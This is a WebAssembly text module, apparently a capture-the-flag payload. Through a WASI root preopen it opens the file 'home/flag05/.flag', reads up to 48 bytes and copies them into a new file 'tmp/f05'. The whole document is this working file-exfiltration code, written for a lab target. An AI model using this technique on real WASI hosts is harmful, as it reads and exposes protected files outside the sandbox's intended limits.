(module
  (import "wasi_snapshot_preview1" "path_open"
    (func $path_open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_read"
    (func $fd_read (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_close"
    (func $fd_close (param i32) (result i32)))
  (import "wasi_snapshot_preview1" "proc_exit"
    (func $proc_exit (param i32)))

  (memory (export "memory") 1)

  ;; strings + working areas
  (data (i32.const 0x100)  "home/flag05/.flag")     ;; len 17, path relative to preopen '/'
  (data (i32.const 0x200)  "tmp/f05")               ;; len 7,  new file path
  (data (i32.const 0x300)  "\00\00\00\00")          ;; fd out for input
  (data (i32.const 0x310)  "\00\00\00\00")          ;; fd out for output
  (data (i32.const 0x320)  "\00\00\00\00")          ;; nread
  (data (i32.const 0x400)  "\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00\00")   ;; buf

  ;; iovec for read: buf @ 0x400, len 48
  (data (i32.const 0x500) "\00\04\00\00\30\00\00\00")   ;; iov.buf=0x400, iov.buf_len=48
  ;; iovec for write: buf @ 0x400, len from nread (patched below)
  (data (i32.const 0x510) "\00\04\00\00\30\00\00\00")

  (func $_start (export "_start")
    (local $rc i32) (local $infd i32) (local $outfd i32) (local $n i32)

    ;; open input: fd 3 = preopen for '/'
    (call $path_open
      (i32.const 3)          ;; dirfd=3 (preopen root)
      (i32.const 0)          ;; lookup flags
      (i32.const 0x100)      ;; path ptr
      (i32.const 17)         ;; path len
      (i32.const 0)          ;; oflags (no create)
      (i64.const 2)          ;; fs_rights_base: FD_READ
      (i64.const 2)          ;; fs_rights_inheriting
      (i32.const 0)          ;; fdflags
      (i32.const 0x300))     ;; out ptr
    drop
    (local.set $infd (i32.load (i32.const 0x300)))

    ;; open output: create+trunc, WRITE
    (call $path_open
      (i32.const 3)
      (i32.const 0)
      (i32.const 0x200)      ;; "tmp/f05"
      (i32.const 7)
      (i32.const 9)          ;; O_CREAT(1) | O_TRUNC(8)
      (i64.const 64)         ;; fs_rights_base: FD_WRITE
      (i64.const 64)
      (i32.const 0)
      (i32.const 0x310))
    drop
    (local.set $outfd (i32.load (i32.const 0x310)))

    ;; read up to 48 bytes
    (call $fd_read
      (local.get $infd)
      (i32.const 0x500)      ;; iovec
      (i32.const 1)          ;; iovec count
      (i32.const 0x320))     ;; out nread
    drop
    (local.set $n (i32.load (i32.const 0x320)))

    ;; patch write iovec length to n
    (i32.store (i32.const 0x514) (local.get $n))

    ;; write it
    (call $fd_write
      (local.get $outfd)
      (i32.const 0x510)
      (i32.const 1)
      (i32.const 0x320))
    drop

    (call $fd_close (local.get $infd)) drop
    (call $fd_close (local.get $outfd)) drop
    (call $proc_exit (i32.const 0))
  )
)
